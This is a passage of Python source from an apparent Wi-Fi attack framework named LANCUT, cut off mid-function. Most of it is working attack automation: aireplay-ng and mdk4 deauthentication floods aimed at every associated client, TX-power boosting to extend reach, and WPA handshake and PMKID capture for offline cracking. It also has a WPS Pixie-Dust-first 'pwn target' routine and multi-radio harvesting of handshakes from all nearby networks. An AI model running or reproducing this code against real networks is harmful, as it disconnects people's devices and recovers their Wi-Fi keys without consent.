                         "(run Card Check 4)"), NEON_YELLOW
    elif any(k in dl for k in _INJECT_GOOD):
        verdict, vcol = "injection-capable", NEON_GREEN
    elif any(k in dl for k in _INJECT_LIMITED):
        verdict, vcol = "limited / no injection (driver limit)", NEON_YELLOW
    else:
        verdict, vcol = "unknown — run Card Check (4) to test", GHOST
    if inj is True:
        verdict, vcol = "injection WORKING (tested)", NEON_GREEN
    elif inj is False:
        verdict, vcol = "injection NOT working (tested)", RED

    _clear_screen()
    _top()
    _row(f"{NEON_PINK}{BOLD}📡 CARD ADVISOR{RESET}",
         f"{GHOST}what your radio can + what unlocks more{RESET}")
    _sep()
    if offline:
        _row(f"{GHOST}this machine{RESET}",
             f"{NEON_YELLOW}offline — no radio detected{RESET}")
    else:
        _row(f"{GHOST}this card{RESET}",
             f"{NEON_CYAN}{BOLD}{iface or '?'}{RESET} {GHOST}· "
             f"{drv or 'driver ?'}{RESET}")
        _row(f"{GHOST}verdict{RESET}", f"{vcol}● {verdict}{RESET}")
        bands_txt = f"{NEON_GREEN}2.4 GHz{RESET}"
        if five:
            bands_txt += f" {GHOST}+{RESET} {NEON_GREEN}5 GHz{RESET}"
        else:
            bands_txt += f" {GHOST}(no 5 GHz radio){RESET}"
        if six:
            bands_txt += f" {GHOST}+{RESET} {NEON_GREEN}6 GHz (6E){RESET}"
        _row(f"{GHOST}bands{RESET}", bands_txt)
    _bot()

    # What works NOW vs what needs injection — read straight from capability.
    can_inject = inj is True
    print(f"\n  {NEON_CYAN}{BOLD}▌ WHAT WORKS RIGHT NOW{RESET}")

    def cap(label, ok_now, need=""):
        mark = f"{GREEN}✓{RESET}" if ok_now else f"{RED}✗{RESET}"
        tail = "" if ok_now else f"  {GHOST}— {need}{RESET}"
        col = "" if ok_now else GHOST
        print(f"    {mark} {col}{label}{RESET}{tail}")
    cap("Scan / map networks", True)
    cap("Passive handshake capture (z — single or wide-net harvest)", True)
    cap("Offline cracking (x — auto or manual) + Forge (g)", True)
    cap("Deauth (3) / active discovery", can_inject, "needs injection")
    cap("PMKID capture (5)", can_inject, "needs injection (transmits)")
    cap("WPS attacks (p) — Pixie / PIN / brute", can_inject,
        "needs injection")

    if can_inject:
        print(f"\n  {GREEN}{BOLD}● every attack path is unlocked on this card. "
              f"you're fully loaded.{RESET}")
        if ask("Enter to return · [c] full adapter catalogue",
               default="").strip().lower().startswith("c"):
            _render_adapter_catalogue(state)
        return

    # Some rtw88 USB chips (unlike the PCIe parts) have an out-of-tree DKMS
    # driver that DOES enable monitor+injection — a real, specific unlock for
    # the adapter already in hand. Honest: only the USB chips, only these repos.
    _dkms = {"8822bu": "morrownr/88x2bu", "8812bu": "morrownr/88x2bu",
             "8821cu": "morrownr/8821cu"}
    _hit = next((v for k, v in _dkms.items() if k in dl), None)
    if _hit:
        print(f"\n  {NEON_GREEN}{BOLD}▌ GOOD NEWS — your adapter may be "
              f"rescuable{RESET}")
        print(f"    {GHOST}this USB chip's in-kernel rtw88 driver can't inject, "
              f"but the{RESET}")
        print(f"    {GHOST}out-of-tree {RESET}{NEON_CYAN}{_hit}{RESET} "
              f"{GHOST}DKMS driver enables real monitor+injection.{RESET}")
        print(f"    {GHOST}install it, replug, then Card Check (4) to confirm. "
              f"PCIe rtw88 parts{RESET}")
        print(f"    {GHOST}(like the 8821CE) have no such fix — passive only."
              f"{RESET}")

    # Honest upgrade path — the one real bottleneck is the radio, not the panel.
    print(f"\n  {NEON_YELLOW}▌ THE UNLOCK: an injection-capable USB adapter"
          f"{RESET}")
    print(f"    {GHOST}no software can make a non-injecting chip inject — "
          f"this is a{RESET}")
    print(f"    {GHOST}kernel-driver limit of the radio, not LANCUT. A "
          f"~$15–45 USB{RESET}")
    print(f"    {GHOST}adapter turns on deauth, PMKID, WPS and active "
          f"discovery —{RESET}")
    print(f"    {GHOST}every greyed action above.{RESET}")
    print(f"\n  {NEON_CYAN}{BOLD}▌ RECOMMENDED CHIPSETS{RESET} "
          f"{GHOST}(real Linux-injecting radios){RESET}")
    for chip, boards, bands, why, price in _ADAPTER_RECS:
        print(f"    {NEON_GREEN}{BOLD}{chip}{RESET}  {GHOST}{bands} · "
              f"{price} (approx, varies){RESET}")
        print(f"      {GHOST}boards:{RESET} {boards}")
        for ln in _wrap(why, PANEL_W - 6):
            print(f"      {GHOST}{ln}{RESET}")
    print(f"\n  {GHOST}tip: plug it in, re-run LANCUT, pick that adapter at the "
          f"interface prompt,{RESET}")
    print(f"  {GHOST}then Card Check (4) to confirm injection before you rely "
          f"on it.{RESET}")
    if ask("Enter to return · [c] full adapter catalogue (every card)",
           default="").strip().lower().startswith("c"):
        _render_adapter_catalogue(state)


# What each OPTIONAL tool unlocks (for the honest NEEDS board). Core RF tools
# (iw/ip/airodump/aireplay/aircrack) are required and handled separately.
_TOOL_UNLOCKS = [
    ("hashcat",       "hashcat",     "GPU cracking + the smart pipeline"),
    ("hcxdumptool",   "hcxdumptool", "clientless PMKID capture (5)"),
    ("hcxpcapngtool", "hcxtools",    "convert .cap → hashcat .hc22000 (6)"),
    ("wash",          "reaver",      "WPS scanning (p)"),
    ("reaver",        "reaver",      "WPS PIN / Pixie-Dust attack (p)"),
    ("pixiewps",      "pixiewps",    "WPS Pixie-Dust math (p)"),
    ("bully",         "bully",       "WPS fallback engine (p)"),
    ("john",          "john",        "extra cracking engine"),
]


def do_needs(state):
    """The honest NEEDS board: reads your REAL card + tools and shows, with zero
    guessing, exactly what works on THIS setup right now, what's blocked, and the
    specific adapter or package that unlocks each blocked thing. 'Works now' means
    the panel actually DETECTED the capability — nothing here is assumed or faked.
    It is driven by the same live model the menu greys out from, so it can never
    disagree with the panel."""
    m = _panel_model(state)
    items = [it for _t, _h, g in m["menu"] for it in g]
    # System/info actions are always available — they aren't a "need".
    INFO = {"n", "j", "k", "?", "s", "q", "i", "c", "o", "u"}
    works = [it for it in items if it["lit"] and it["key"] not in INFO]
    blocked = [it for it in items if not it["lit"]]
    inj = state.get("injection")
    offline = bool(state.get("offline"))

    _clear_screen()
    _top()
    _row(f"{NEON_PINK}{BOLD}🧰 WHAT I NEED{RESET}",
         f"{GHOST}honest — reads your real card + tools{RESET}")
    _sep()
    # ── the blunt injection truth, front and centre ──
    if offline:
        _row(f"{NEON_YELLOW}● OFFLINE{RESET} {GHOST}— no radio in use; crack / "
             f"forge / convert / verify / results work here{RESET}")
    elif inj is True:
        _row(f"{NEON_GREEN}● INJECTION: WORKING{RESET} {GHOST}— every attack "
             f"path is unlocked on this card{RESET}")
    elif inj is False:
        _row(f"{RED}● INJECTION: NOT WORKING on this card right now{RESET}")
        for ln in _wrap("so deauth (3), PMKID (5), WPS (p) and Evil Twin (e) "
                        "can't transmit until you add an injection-capable "
                        "adapter. Passive capture + cracking still work.",
                        PANEL_W - 6):
            _row(f"  {GHOST}{ln}{RESET}")
    else:
        _row(f"{GHOST}● INJECTION: untested — run Card check (4) to confirm it "
             f"before you rely on it{RESET}")
    _bot()

    # ── works now ──
    print(f"\n  {NEON_GREEN}{BOLD}▌ WORKS NOW{RESET} "
          f"{GHOST}— detected on this setup{RESET}")
    if works:
        for it in works:
            print(f"    {GREEN}✓{RESET} {_FRAME}[{NEON_CYAN}{BOLD}{it['key']}"
                  f"{RESET}{_FRAME}]{RESET} {it['label']}")
    else:
        print(f"    {GHOST}— run a scan / plug in a card to light actions up{RESET}")

    # ── blocked now + the exact unlock ──
    if blocked:
        print(f"\n  {RED}{BOLD}▌ BLOCKED RIGHT NOW{RESET} "
              f"{GHOST}— and the real reason{RESET}")
        for it in blocked:
            print(f"    {RED}✗{RESET} {GHOST}[{it['key']}]{RESET} {it['label']}")
            for ln in _wrap(it["note"], PANEL_W - 10):
                print(f"        {GHOST}{ln}{RESET}")

    # ── THE UNLOCK: an injecting adapter (only when that's the real blocker) ──
    if inj is False:
        print(f"\n  {NEON_YELLOW}{BOLD}▌ THE UNLOCK — an injection-capable "
              f"USB adapter{RESET}")
        for ln in _wrap("No software can make a non-injecting chip inject — "
                        "it's a kernel/driver limit of the RADIO, not the "
                        "panel. A ~$15–45 USB adapter turns on every greyed "
                        "attack above.", PANEL_W - 6):
            print(f"    {GHOST}{ln}{RESET}")
        print(f"\n  {NEON_CYAN}{BOLD}  real Linux-injecting chipsets:{RESET}")
        for chip, boards, bands, why, price in _ADAPTER_RECS[:4]:
            print(f"    {NEON_GREEN}{BOLD}{chip}{RESET}  {GHOST}{bands} · "
                  f"{price}{RESET}")
            print(f"      {GHOST}boards: {boards}{RESET}")
        print(f"    {GHOST}plug it in → re-run LANCUT → pick it at the "
              f"interface prompt → Card check (4).{RESET}")

    # ── missing optional tools ──
    tools = state.get("tools", {})
    miss = [(b, pkg, why) for b, pkg, why in _TOOL_UNLOCKS if not tools.get(b)]
    if miss:
        print(f"\n  {NEON_PURPLE}{BOLD}▌ MISSING TOOLS{RESET} "
              f"{GHOST}— install to unlock{RESET}")
        for _b, pkg, why in miss:
            print(f"    {RED}✗{RESET} {NEON_CYAN}{pkg}{RESET} {GHOST}→ {why}"
                  f"{RESET}")
        pkgs = " ".join(sorted({pkg for _b, pkg, _w in miss}))
        print(f"    {GHOST}Arch:{RESET} sudo pacman -S {pkgs}")
    else:
        print(f"\n  {GREEN}✓ every optional tool is installed.{RESET}")

    print(f"\n  {GHOST}Card check (4) = test injection for real · the deeper "
          f"adapter guide lives inside it.{RESET}")
    ask("press Enter to return to the panel", default="")


def deauth_cmd(count, bssid, client, iface):
    """Build an aireplay-ng deauth command; omit -c for a broadcast deauth."""
    cmd = ["aireplay-ng", "--deauth", str(count), "-a", bssid]
    if client and client.upper() != "FF:FF:FF:FF:FF:FF":
        cmd += ["-c", client]
    cmd.append(iface)
    return cmd


def _ap_clients(state, ap):
    """MAC addresses currently associated to this AP, from the last scan's station
    list. Used to turn a 'broadcast' deauth into a DIRECTED hit on every real
    client — far more effective at actually knocking devices offline."""
    b = (ap.get("bssid") or "").upper()
    out = []
    for s in state.get("stations", []):
        if (s.get("bssid") or "").upper() == b:
            m = (s.get("mac") or "").upper()
            if m and m != "FF:FF:FF:FF:FF:FF" and m not in out:
                out.append(m)
    return out


def _blast_deauth(iface, bssid, client, burst, clients=None):
    """Send one deauth volley. A DIRECTED target is hit straight. A BROADCAST
    target (FF:FF:FF:FF:FF:FF) is made to actually clear the AP: hit every known
    associated client DIRECTLY — `aireplay -c` sends the deauth to BOTH the client
    and the AP, which real devices honour far more than a lone broadcast frame —
    then send one broadcast frame to catch any client we didn't enumerate. No
    fake: if we have no client list, it falls back to the plain broadcast frame."""
    if client and client.upper() != "FF:FF:FF:FF:FF:FF":
        run(deauth_cmd(burst, bssid, client, iface))
        return
    for mac in (clients or []):
        run(deauth_cmd(burst, bssid, mac, iface))
    run(deauth_cmd(burst, bssid, "FF:FF:FF:FF:FF:FF", iface))


def _boost_tx(iface):
    """Push the radio to the strongest TX power it will give, for a longer-reaching
    deauth/broadcast. Reports only the REAL achieved dBm the card reports back
    (never a claimed 'max'); returns it, or None if the card wouldn't raise it."""
    dbm = _max_txpower(iface)
    if dbm:
        info(f"TX power → {BOLD}{dbm} dBm{RESET} "
             f"{GHOST}(strongest this card reports){RESET}")
    return dbm


def detect_pmf(iface, bssid, channel, secs=6):
    """Read the target's Protected-Management-Frames (802.11w) policy straight from
    its beacon, on the air — real, listen-only (zero extra TX). Returns:
      "required" → MFPR=1: deauth/disassoc are cryptographically protected and
                   IGNORED. NO injector can knock a client off — THIS is why a
                   modern phone won't drop.
      "capable"  → MFPC=1 only: PMF optional; classic deauth may still work.
      "off"      → beacon seen, neither bit set: ordinary deauth works.
      None       → couldn't read a beacon / no tshark (never guesses).
    Needs tshark + a monitor iface. Best-effort; never fakes a verdict."""
    if not shutil.which("tshark"):
        return None
    run(["iw", "dev", iface, "set", "channel", str(channel)])
    b = (bssid or "").lower()
    out = capture(["tshark", "-i", iface, "-a", f"duration:{secs}",
                   "-Y", f"wlan.fc.type_subtype==0x08 && wlan.bssid=={b}",
                   "-T", "fields", "-e", "wlan.rsn.capabilities.mfpr",
                   "-e", "wlan.rsn.capabilities.mfpc"], timeout=secs + 10)
    seen = mfpr = mfpc = False
    for line in out.splitlines():
        if not line.strip():
            continue
        seen = True
        cols = line.split("\t")
        if cols and cols[0].strip() in ("1", "True", "true"):
            mfpr = True
        if len(cols) > 1 and cols[1].strip() in ("1", "True", "true"):
            mfpc = True
    if not seen:
        return None
    return "required" if mfpr else "capable" if mfpc else "off"


def _warn_if_pmf(iface, bssid, channel):
    """Check PMF before a deauth and warn HONESTLY when it can't work. Returns the
    detect_pmf verdict. 'required' = deauth is futile (protocol-blocked), so the
    operator is told plainly instead of watching a dead attack — the no-fake rule
    applied to a capability we actually can't deliver on this target."""
    pmf = detect_pmf(iface, bssid, channel)
    if pmf == "required":
        warn("PMF / 802.11w is REQUIRED on this AP — deauth & disassoc frames are "
             "cryptographically protected and IGNORED. No adapter can kick a "
             "client off (this is why your phone won't drop).")
        info("real options: (a) it's your own test AP → disable PMF / 802.11w "
             "(set it to 'disabled' or 'optional', not 'required'), then retry; "
             "(b) capture PASSIVELY — wait for a natural (re)connect; (c) for an "
             "evil twin, power the real AP off so clients roam on their own.")
    elif pmf == "capable":
        info(f"{GHOST}PMF optional here — deauth may work; if clients cling, PMF "
             f"is the reason.{RESET}")
    return pmf


def _regdomain():
    """The current wireless regulatory domain (country code), or None. The
    regdomain decides which 5 GHz channels this card may TRANSMIT on and at what
    power, so it's the honest context for a no-TX warning."""
    m = re.search(r"country\s+([A-Z]{2})", capture(["iw", "reg", "get"]))
    return m.group(1) if m else None


def _can_tx_on(iface, ap):
    """True if THIS card can TRANSMIT on the AP's channel right now — the frequency
    is one the radio advertises WITHOUT a 'no IR' / radar / disabled flag (so it's
    regdomain- and DFS-aware). On a 2.4/5 GHz injector like the Alfa AWUS036ACM
    (MT7612U), 5 GHz DFS channels (52-144 on US-FCC) are RX-only until radar is
    cleared, so active attacks there silently send nothing — this is how we know.
    Returns True when it genuinely can't be determined (no phy / unknown freq), so
    we NEVER block on a guess; we only report no-TX on a KNOWN-disabled channel."""
    freq = channel_freq(ap)
    phy = iface_phy(iface)
    if not (freq and phy):
        return True
    txf = supported_frequencies(phy, want=("24", "5", "6"), tx_only=True)
    if not txf:
        return True                 # couldn't read caps → don't block on a guess
    return freq in txf


def _warn_if_no_tx(iface, ap):
    """Honest TX-capability check before an active (injecting) attack. Warns when
    the card can't transmit on the target's channel under the current regdomain
    (5 GHz DFS 'no-IR' / radar, or a band this card/regdomain doesn't permit) —
    the classic silent-fail on a 2.4/5 GHz injector. Returns True when TX is
    blocked here. Never blocks on an unknown; only warns on a known-disabled
    channel. Passive capture (RX) still works on these channels and is unaffected."""
    if _can_tx_on(iface, ap):
        return False
    band = band_of(ap)
    freq = channel_freq(ap)
    dfs = band == "5" and freq and 5250 <= freq <= 5730
    warn(f"{RED}no-TX on this channel{RESET} — your adapter can't TRANSMIT on "
         f"{channel_detail(ap)} under the current regdomain"
         + (" (5 GHz DFS: radar-protected, listen-only until cleared)"
            if dfs else "")
         + ". Deauth / WPS / active capture would send NOTHING here.")
    info(f"{GHOST}regdomain {_regdomain() or '?'} · options: target a non-DFS "
         f"channel (UNII-1 36-48 / UNII-3 149-165), capture PASSIVELY (RX works "
         f"here), or — if authorized for this site — set a regdomain that permits "
         f"TX on this channel.{RESET}")
    return True


def _slug(s, maxlen=24):
    """Filesystem-safe token from an ESSID (or 'hidden')."""
    s = (s or "").strip() or "hidden"
    s = re.sub(r"[^\w.-]", "-", s)
    s = re.sub(r"-{2,}", "-", s).strip("-_.") or "hidden"
    return s[:maxlen]


def _capture_name(ap, kind="handshake"):
    """Readable capture basename: <essid>_<last3octets>_<timestamp>."""
    tag = re.sub(r"[^0-9A-Fa-f]", "", ap.get("bssid", ""))[-6:].upper() or "000000"
    return (f"{_slug(ap.get('essid'))}_{tag}_"
            f"{datetime.now():%Y%m%d_%H%M%S}")


def capture_handshake(iface, ap, client, timeout, workdir, burst=4,
                      passive=False, clients=None):
    """Capture a WPA handshake. With passive=True, just LISTEN (no deauth) —
    works on cards that can't inject; catches a handshake whenever a device
    connects or reconnects to the AP on its own. When deauthing a BROADCAST
    target, `clients` (associated MACs) lets it hit every client directly so the
    AP is really cleared, not just nudged with one broadcast frame."""
    if six_ghz_blocked(ap, "handshake capture", iface):
        return None
    bssid, channel = ap["bssid"], ap["channel"]
    prefix = os.path.join(workdir, _capture_name(ap))
    cap_file = f"{prefix}-01.cap"

    mode = "passive listen" if passive else "deauth + capture"
    info(f"locking to channel {channel}, capturing from {bssid} ({mode}) ...")
    if not passive:
        _boost_tx(iface)                       # strongest TX for a reaching deauth
        _warn_if_pmf(iface, bssid, channel)    # honest: deauth is futile under PMF
        if _warn_if_no_tx(iface, ap):          # honest: card can't TX here (DFS…)
            info(f"{GHOST}switching to PASSIVE listen for this channel — RX works; "
                 f"waiting for a natural (re)connect.{RESET}")
            passive = True                     # RX-only here: don't fake a deauth
        bcast = not (client and client.upper() != "FF:FF:FF:FF:FF:FF")
        if bcast and clients:
            info(f"broadcast deauth → hitting {BOLD}{len(clients)}{RESET} "
                 f"associated client(s) directly + broadcast")
        rf_audit({"workdir": workdir}, "deauth+capture", bssid, channel,
                 detail=("targeted " + client) if not bcast else "broadcast")
    dump = subprocess.Popen(
        ["airodump-ng", *_airodump_lock_args(ap), "--bssid", bssid,
         "-w", prefix, iface],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )

    try:
        deadline = time.time() + timeout
        round_no = 0
        last_size = -1
        last_check = 0.0
        partial_noted = False
        while time.time() < deadline:
            round_no += 1
            if not passive:
                _blast_deauth(iface, bssid, client, burst, clients)
            # Poll once a second, but re-validate the (growing) capture only when
            # new frames landed AND at most once every 3s. On a busy channel the
            # .cap grows every second, and aircrack-ng re-parses the WHOLE file
            # each run — checking every second is O(n²) over the capture and the
            # parse (>1s on a big cap) stalls the countdown + the next deauth. The
            # 3s throttle keeps handshake latency low without the re-parse storm.
            for _ in range(5):
                remaining = int(deadline - time.time())
                if remaining <= 0:
                    break
                label = "listening for a natural handshake" if passive \
                    else f"deauth round {round_no}"
                timetag = f"{remaining:3d}s left" if remaining <= 86400 \
                    else "listening…"
                print(f"\r  {DIM}{label}, {timetag} — "
                      f"waiting for handshake…{RESET}   ", end="", flush=True)
                time.sleep(1)
                sz = os.path.getsize(cap_file) if os.path.exists(cap_file) else 0
                now = time.time()
                if sz != last_size and now - last_check >= 3:
                    last_size = sz
                    last_check = now
                    if has_handshake(cap_file, bssid):
                        # has_handshake (aircrack-ng's loose "(N handshake)")
                        # only TRIGGERS a check — it can fire on an incomplete
                        # EAPOL set that hashcat/aircrack can't actually crack.
                        # Gate success on the ground-truth, hc22000-backed
                        # crackability instead, so we never declare victory (or
                        # stop early) on a useless .cap. A partial grab keeps the
                        # loop running until a real crackable pair/PMKID lands.
                        q, crk = handshake_quality(cap_file, bssid)
                        if crk:
                            print()
                            ok(f"{BOLD}{GREEN}handshake captured!{RESET}")
                            info(f"quality: {q}")
                            notify("LANCUT — handshake captured",
                                   ap.get("essid") or bssid)
                            return cap_file
                        if not partial_noted:
                            partial_noted = True
                            print()
                            info(f"{GHOST}partial handshake seen ({q}) — not yet "
                                 f"crackable; still listening for a complete "
                                 f"M1/M2+M3/M4 or PMKID …{RESET}")
        print()
        warn("timed out without a handshake "
             "(client may be idle or out of range)")
        return cap_file if os.path.exists(cap_file) else None
    finally:
        _stop(dump)


def _second_capture_radio(state):
    """A monitor-capable iface on a DIFFERENT radio than the primary — so one card
    can LISTEN for the handshake while the primary keeps deauthing. Returns a
    managed iface name to hand to MonitorMode, or None if there's no spare radio.
    A non-injecting card (rtw88) is perfectly fine here: it only has to receive."""
    prim = state.get("iface")
    pphy = iface_phy(prim)
    for p, name, _typ in interface_table():
        if p and p != pphy:
            mgd = managed_iface_on_phy(p, name)
            if mgd and mgd != prim:
                return mgd
    return None


def _capture_escalate(state, ap, total=90):
    """Capture that WON'T give up: try the cheapest/stealthiest technique first and
    escalate only if it fails — clientless PMKID (PMF-proof, no deauth) → passive
    handshake (silent) → targeted deauth handshake (loud, hits every client). Each
    rung is time-boxed from `total`; returns the FIRST capture with real crackable
    content (handshake/PMKID), or None. Composes the existing attacks into one
    reliable ladder — nothing new on the wire, just smarter ordering."""
    iface = state.get("iface")
    if not (ap and iface):
        return None
    bssid = ap.get("bssid")
    rung = max(15, total // 3)
    if state["tools"].get("hcxdumptool"):
        out = run_pmkid(state, rung, target=ap)
        if out and has_crackable(out, bssid):
            ok("escalation → PMKID landed (clientless, PMF-proof)")
            return out
        info("escalation: no PMKID — trying a passive handshake …")
    cap = capture_handshake(iface, ap, "FF:FF:FF:FF:FF:FF", rung,
                            state["workdir"], passive=True)
    if cap and has_crackable(cap, bssid):
        ok("escalation → passive handshake landed (silent)")
        return cap
    if state.get("injection") is not False:
        info("escalation: no silent catch — targeted deauth handshake …")
        cap = capture_handshake(iface, ap, "FF:FF:FF:FF:FF:FF", rung,
                                state["workdir"],
                                burst=state.get("deauth_burst", 8),
                                clients=_ap_clients(state, ap))
        if cap and has_crackable(cap, bssid):
            ok("escalation → deauth handshake landed")
            return cap
    # Final rung: mdk4 mode-d flood (sends BOTH deauth AND disassoc frames — some
    # clients ignore deauth but honour disassoc) in the background while we capture
    # passively. Skipped when PMF is REQUIRED (management frames are protected, so
    # neither works) or there's no injection/mdk4 — never a wasted, faked volley.
    ch = str(ap.get("channel", "")).strip()
    if (shutil.which("mdk4") and state.get("injection") is not False
            and ch.isdigit()
            and classify_security(ap).get("pmf") != "required"):
        bl = _write_tmp_wordlist(state["workdir"], "_esc_mdk4.txt", [bssid])
        mp = None
        if bl:
            info("escalation: mdk4 deauth/disassoc flood + passive capture …")
            try:
                mp = subprocess.Popen(["mdk4", iface, "d", "-b", bl, "-c", ch],
                                      stdout=subprocess.DEVNULL,
                                      stderr=subprocess.DEVNULL,
                                      start_new_session=True)
            except OSError:
                mp = None
            cap = capture_handshake(iface, ap, "FF:FF:FF:FF:FF:FF", rung,
                                    state["workdir"], passive=True)
            if mp:
                _stop(mp)
            try:
                os.remove(bl)
            except OSError:
                pass
            if cap and has_crackable(cap, bssid):
                ok("escalation → handshake via mdk4 deauth/disassoc flood")
                return cap
    warn("escalation: nothing crackable this pass (weak signal / PMF / idle AP)")
    return None


def _pwn_target(state, ap, budget=75):
    """Fastest-win acquisition for ONE target, shared by Capture / Auto-pwn /
    Campaign so every flow gets the same ladder: WPS Pixie-Dust FIRST (offline
    math, seconds, no handshake/crack needed) when the AP has unlocked WPS and we
    can inject, else the escalation ladder (PMKID → passive → deauth → mdk4). WPS
    recovery saves its own result. Returns (kind, value): ("wps", psk) when WPS
    recovered the key outright, ("cap", path) for a crackable capture, or
    (None, None) when nothing landed."""
    tools = state.get("tools", {})
    inj = state.get("injection") is True
    if (ap and ap.get("wps_ver") and not ap.get("wps_locked") and inj
            and tools.get("pixiewps")):
        info("WPS unlocked → Pixie-Dust + vendor PINs first (fastest path) …")
        psk = None
        try:
            _, psk = wps_recover(state, ap, fast=True)
        except KeyboardInterrupt:
            psk = None
        except Exception as exc:  # noqa: BLE001
            warn(f"wps: {exc}")
        if psk:
            return ("wps", psk)
    cap = _capture_escalate(state, ap, budget)
    if cap and has_crackable(cap, ap.get("bssid")):
        return ("cap", cap)
    return (None, None)


def _third_radio(state, used_phys):
    """A monitor-capable iface on a phy NOT already in use (primary + 2nd capture
    radio) — the THIRD card, free to harvest everything else. None if there's no
    spare. A non-injecting rtw88 is fine; it only receives."""
    used_phys = used_phys or set()
    for p, name, _typ in interface_table():
        if p and p not in used_phys:
            mgd = managed_iface_on_phy(p, name)
            if mgd:
                return mgd
    return None


def _bg_harvest_start(state):
    """THREE-RADIO orchestration: while two cards capture+deauth ONE target, put a
    third card (if present) into monitor mode and run a passive, all-channel
    airodump harvest to the workdir — so you keep collecting handshakes/PMKIDs from
    every OTHER network at the same time, at zero extra TX. Returns a teardown
    callable (a harmless no-op when there's no third radio, so callers never
    branch). Honest: it only starts when a real spare radio comes up."""
    prim = state.get("iface")
    second = _second_capture_radio(state)
    used = {iface_phy(prim)}
    if second:
        used.add(iface_phy(second))
    third = _third_radio(state, used)
    if not third:
        return lambda: None
    try:
        mon = MonitorMode(third)
        mon.__enter__()
    except Exception:                      # noqa: BLE001 — no 3rd radio harvest
        return lambda: None
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    prefix = os.path.join(state["workdir"], f"bgharvest_{ts}")
    try:
        proc = subprocess.Popen(
            ["airodump-ng", *_airodump_band_args(mon.iface,
                                                 state.get("band", "abg")),
             "-w", prefix, "--output-format", "pcap,csv", mon.iface],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except OSError:
        try:
            mon.__exit__(None, None, None)
        except Exception:                  # noqa: BLE001
            pass
        return lambda: None
    ok(f"3rd radio {BOLD}{mon.iface}{RESET} background-harvesting all channels "
       f"{GHOST}(passive, zero TX){RESET}")

    def _teardown():
        _stop(proc)
        try:
            mon.__exit__(None, None, None)
        except Exception:                  # noqa: BLE001
            pass
    return _teardown


def capture_handshake_dual(state, ap, client, timeout, clients=None):
    """Two-radio capture: the PRIMARY injector keeps deauthing while a SECOND radio
    listens on the AP's channel for the handshake — the injector never pauses to
    capture, so clients drop and get caught in parallel. Falls back to single-radio
    capture_handshake (honestly) if no spare radio comes up — never pretends."""
    second = _second_capture_radio(state)
    if not second:
        info("no spare radio found — using single-card capture.")
        return capture_handshake(state["iface"], ap, client, timeout,
                                 state["workdir"], burst=state["deauth_burst"],
                                 clients=clients)
    try:
        mon2 = MonitorMode(second)
        mon2.__enter__()
    except Exception as exc:  # noqa: BLE001
        warn(f"second radio {second} wouldn't enter monitor mode ({exc}) — "
             "single-card capture.")
        return capture_handshake(state["iface"], ap, client, timeout,
                                 state["workdir"], burst=state["deauth_burst"],
                                 clients=clients)
    cap_iface = mon2.iface
    bssid, channel = ap["bssid"], ap["channel"]
    # A 6 GHz target needs BOTH radios to do 6 GHz (listener hears it, injector
    # reaches it). If either can't, tear the 2nd radio down and fall back to the
    # single-card path, which gates 6 GHz honestly — never a silent 6 GHz no-op.
    if ap.get("band") == "6ghz" and not (card_can_6ghz(cap_iface)
                                         and card_can_6ghz(state["iface"])):
        try:
            mon2.__exit__(None, None, None)
        except Exception:  # noqa: BLE001
            pass
        info("6 GHz target — a radio here lacks 6 GHz; using single-card path.")
        return capture_handshake(state["iface"], ap, client, timeout,
                                 state["workdir"], burst=state["deauth_burst"],
                                 clients=clients)
    prefix = os.path.join(state["workdir"], _capture_name(ap))
    cap_file = f"{prefix}-01.cap"
    primary = state["iface"]
    info(f"dual-radio: deauth on {BOLD}{primary}{RESET} · capture on "
         f"{BOLD}{cap_iface}{RESET} {GHOST}({card_driver(cap_iface) or '?'}){RESET}"
         f" — {channel_detail(ap)}")
    # Both radios must sit on the AP's channel/frequency: airodump holds it on the
    # capture card; aireplay injects on the primary, so pin the primary too
    # (6 GHz → real frequency tuning via _tune_iface).
    _tune_iface(cap_iface, ap)
    _tune_iface(primary, ap)
    _boost_tx(primary)
    _warn_if_pmf(primary, bssid, channel)
    dump = subprocess.Popen(
        ["airodump-ng", *_airodump_lock_args(ap), "--bssid", bssid, "-w", prefix,
         cap_iface], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        deadline = time.time() + timeout
        last_size, round_no, last_check = -1, 0, 0.0
        partial_noted = False
        while time.time() < deadline:
            round_no += 1
            _blast_deauth(primary, bssid, client, state["deauth_burst"], clients)
            for _ in range(5):
                remaining = int(deadline - time.time())
                if remaining <= 0:
                    break
                print(f"\r  {DIM}dual-radio capture — deauth round {round_no}, "
                      f"{remaining:3d}s left, waiting for handshake…{RESET}   ",
                      end="", flush=True)
                time.sleep(1)
                sz = os.path.getsize(cap_file) if os.path.exists(cap_file) else 0
                now = time.time()
                # Same throttle as single-radio: re-parse only on growth, ≤1/3s.
                if sz != last_size and now - last_check >= 3:
                    last_size = sz
                    last_check = now
                    if has_handshake(cap_file, bssid):
                        # Gate on ground-truth crackability, not aircrack-ng's
                        # loose count (see single-radio capture_handshake).
                        q, crk = handshake_quality(cap_file, bssid)
                        if crk:
                            print()
                            ok(f"{BOLD}{GREEN}handshake captured (2-radio)!{RESET}")
                            info(f"quality: {q}")
                            notify("LANCUT — handshake captured",
                                   ap.get("essid") or bssid)
                            return cap_file
                        if not partial_noted:
                            partial_noted = True
                            print()
                            info(f"{GHOST}partial handshake seen ({q}) — not yet "
                                 f"crackable; still listening …{RESET}")
        print()
        warn("timed out (2-radio) — no handshake (client idle or out of range)")
        return cap_file if os.path.exists(cap_file) else None
    finally:
        _stop(dump)
        try:
            mon2.__exit__(None, None, None)
        except Exception:  # noqa: BLE001
            pass


def deauth_only(iface, ap, client, duration, clients=None):
    """Standalone deauth: disconnect a target. duration 0 = until Ctrl-C. For a
    BROADCAST target, `clients` (associated MACs) makes it hit every client
    directly so devices actually drop, not just receive one broadcast frame."""
    if six_ghz_blocked(ap, "deauth", iface):
        return
    bssid, channel = ap["bssid"], ap["channel"]
    # aireplay must transmit on the AP's channel/frequency (6 GHz → set freq).
    _tune_iface(iface, ap)
    _boost_tx(iface)                           # strongest TX for a reaching deauth
    _warn_if_pmf(iface, bssid, channel)        # honest: deauth is futile under PMF
    if _warn_if_no_tx(iface, ap):              # card can't TX here → deauth is futile
        info("deauth aborted — nothing would transmit on this channel. "
             "(Use Capture's passive mode to catch a natural handshake here.)")
        return

    bcast = client.upper() == "FF:FF:FF:FF:FF:FF"
    scope = (f"all clients (broadcast → {len(clients)} direct)" if bcast and clients
